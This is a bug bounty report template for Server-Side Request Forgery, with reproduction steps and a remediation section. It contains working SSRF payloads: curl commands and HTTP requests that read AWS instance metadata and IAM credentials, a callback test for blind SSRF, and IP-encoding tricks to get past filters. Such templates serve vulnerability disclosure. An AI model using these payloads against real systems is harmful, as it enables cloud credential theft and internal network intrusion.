# SSRF Report Template

## Title
`SSRF via [parameter] in [endpoint] allows [internal access/metadata read/port scan]`

---

## Summary
A Server-Side Request Forgery vulnerability exists in [endpoint] that allows an attacker to make the server send HTTP requests to arbitrary internal or external destinations via the [parameter] parameter.

## Vulnerability Details
- **Type**: CWE-918: Server-Side Request Forgery
- **URL/Asset**: [exact URL]
- **Parameter**: [parameter name, e.g., url, webhook_url, image_url]
- **Severity**: [High/Critical] (CVSS: X.X)

## Steps to Reproduce

### Basic SSRF (Internal Access)
1. Navigate to [feature that accepts URLs]
2. Enter internal URL: `http://127.0.0.1:80`
3. Submit the request
4. Observe: Server returns content from internal service

### Cloud Metadata Access (Critical)
1. Send the following request:
   ```
   POST /api/integrations/webhook
   {"url": "http://169.254.169.254/latest/meta-data/iam/security-credentials/"}
   ```
2. Observe: Response contains AWS IAM role name
3. Follow up with:
   ```
   {"url": "http://169.254.169.254/latest/meta-data/iam/security-credentials/[ROLE_NAME]"}
   ```
4. Observe: Response contains temporary AWS credentials

### Blind SSRF (via Collaborator)
1. Set up Burp Collaborator or similar callback service
2. Send: `{"url": "http://[YOUR_COLLABORATOR_URL]"}`
3. Observe: DNS/HTTP callback received from target server IP

## HTTP Request
```
POST /api/integrations/webhook HTTP/1.1
Host: target.com
Authorization: Bearer TOKEN
Content-Type: application/json

{"url": "http://169.254.169.254/latest/meta-data/"}
```

## HTTP Response
```
HTTP/1.1 200 OK
Content-Type: application/json

{
  "status": "success",
  "response": "ami-id\nami-launch-index\nami-manifest-path\nhostname\niam/\ninstance-id\n..."
}
```

## Proof of Concept
```bash
# Basic internal access
curl -X POST https://target.com/api/integrations/webhook \
  -H "Authorization: Bearer TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"url": "http://127.0.0.1:80"}'

# AWS metadata
curl -X POST https://target.com/api/integrations/webhook \
  -H "Authorization: Bearer TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"url": "http://169.254.169.254/latest/meta-data/"}'

# If filtered, try bypass:
# Decimal IP: http://2130706433 (127.0.0.1)
# Octal: http://017700000001
# Short: http://127.1
# IPv6: http://[::1]
```

## Impact
An attacker can leverage the server to:
- **Access internal services**: Read data from services not exposed to the internet
- **Steal cloud credentials**: Access AWS/GCP/Azure metadata to obtain temporary credentials
- **Internal port scanning**: Map internal network topology
- **Bypass network controls**: Use the server as a proxy to reach restricted resources

## CVSS Guidance
- Blind SSRF (no response): AV:N/AC:L/PR:L/UI:N/S:C/C:L/I:N/A:N = **5.0**
- SSRF with internal read: AV:N/AC:L/PR:L/UI:N/S:C/C:H/I:N/A:N = **7.7**
- SSRF with cloud metadata: AV:N/AC:L/PR:L/UI:N/S:C/C:H/I:H/A:N = **9.6**

## Suggested Remediation
- Implement URL allowlisting for permitted destinations
- Block requests to private IP ranges (127.0.0.0/8, 10.0.0.0/8, 172.16.0.0/12, 169.254.0.0/16)
- Disable URL scheme redirects (file://, gopher://, dict://)
- Use IMDSv2 on AWS instances (requires token-based access to metadata)
